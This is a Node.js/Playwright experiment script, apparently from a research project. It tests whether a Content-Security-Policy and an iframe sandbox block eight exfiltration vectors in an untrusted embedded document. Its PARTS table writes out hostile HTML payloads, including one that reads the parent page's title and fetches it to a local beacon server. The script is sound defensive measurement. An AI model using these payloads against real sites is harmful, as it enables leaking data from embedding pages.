// Experiment: does the sandbox stop active content in an untrusted filing?
//
//   CSP="$(.venv/bin/python -c 'from app.sandbox import csp; print(csp())')" node paper/tools/sandbox_check.mjs > paper/data/sandbox_check.json
//
// Hostile test documents try eight ways to reach a "beacon" server on another origin (inline script, external
// script, image, stylesheet import, auto-submitted form, meta refresh, top-level navigation, reading the embedding
// page). The document is served on a separate origin and embedded in a page on a third origin, in four set-ups:
// no protection (control), the Content-Security-Policy (CSP) of app/sandbox.py only, the viewer's <iframe sandbox="">
// only, and both layers as deployed. The beacon counts which attempts arrive. Real Google Chrome via Playwright.
import { createServer } from 'node:http'
import { createRequire } from 'node:module'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'

const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..', '..')
const require = createRequire(join(ROOT, 'web', 'package.json'))
const { chromium } = require('@playwright/test')

const CSP = process.env.CSP
if (!CSP) throw new Error('set CSP to the output of app.sandbox.csp()')
const P_APP = 47811, P_DOC = 47812, P_BEACON = 47813
const B = `http://127.0.0.1:${P_BEACON}`
const VECTORS = ['inline-script', 'external-script', 'image', 'css-import', 'form-submit', 'meta-refresh', 'top-navigation', 'read-parent']

const hits = new Set()
const beacon = createServer((req, res) => {
  const v = new URL(req.url, B).pathname.slice(1).split('/')[0]
  if (VECTORS.includes(v)) hits.add(v)
  res.writeHead(200, { 'Content-Type': v === 'external-script' ? 'text/javascript' : 'text/plain', 'Access-Control-Allow-Origin': '*' })
  res.end(v === 'external-script' ? '/* loaded */' : 'ok')
})

// one document per attempt, so that one attempt (e.g. a form that navigates the frame away) cannot hide another
const PARTS = {
  'inline-script': `<script>fetch("${B}/inline-script").catch(() => {})</script>`,
  'external-script': `<script src="${B}/external-script"></script>`,
  'image': `<img src="${B}/image" alt="">`,
  'css-import': `<style>@import url("${B}/css-import");</style>`,
  'form-submit': `<form id="f" action="${B}/form-submit" method="get"><input name="x" value="1"></form>
                  <script>document.getElementById("f").submit()</script>`,
  'meta-refresh': `<meta http-equiv="refresh" content="0;url=${B}/meta-refresh">`,
  'top-navigation': `<script>try { window.top.location = "${B}/top-navigation" } catch (e) {}</script>`,
  'read-parent': `<script>try { const t = window.parent.document.title; fetch("${B}/read-parent?t=" + t) } catch (e) {}</script>`,
}
const hostile = (v) => `<!doctype html><html><head><meta charset="utf-8"></head><body><h1>Annual report (test document)</h1>${PARTS[v]}</body></html>`

let mode = 'control'
const docServer = createServer((req, res) => {
  const h = { 'Content-Type': 'text/html; charset=utf-8' }
  if (mode === 'csp' || mode === 'both') h['Content-Security-Policy'] = CSP
  res.writeHead(200, h)
  res.end(hostile(new URL(req.url, 'http://x').searchParams.get('v')))
})
const appServer = createServer((req, res) => {
  const sb = mode === 'iframe' || mode === 'both' ? ' sandbox=""' : ''
  const v = new URL(req.url, 'http://x').searchParams.get('v')
  res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' })
  res.end(`<!doctype html><title>secret-session-title</title><h1>viewer</h1>
<iframe${sb} src="http://127.0.0.1:${P_DOC}/doc.html?v=${v}" width="800" height="400"></iframe>`)
})

const listen = (s, p) => new Promise((r) => s.listen(p, '127.0.0.1', r))
await Promise.all([listen(beacon, P_BEACON), listen(docServer, P_DOC), listen(appServer, P_APP)])

const browser = await chromium.launch({ channel: 'chrome' })
const result = { measured_at: new Date().toISOString(), csp: CSP, vectors: VECTORS, setups: {} }
for (const m of ['control', 'csp', 'iframe', 'both']) {
  mode = m
  hits.clear()
  for (const v of VECTORS) {
    const ctx = await browser.newContext()
    const page = await ctx.newPage()
    await page.goto(`http://127.0.0.1:${P_APP}/?v=${v}`, { waitUntil: 'load' })
    await page.waitForTimeout(1500)
    await ctx.close()
  }
  result.setups[m] = { reached: VECTORS.filter((v) => hits.has(v)), blocked: VECTORS.filter((v) => !hits.has(v)) }
}
await browser.close()
for (const s of [beacon, docServer, appServer]) s.close()
console.log(JSON.stringify(result, null, 2))
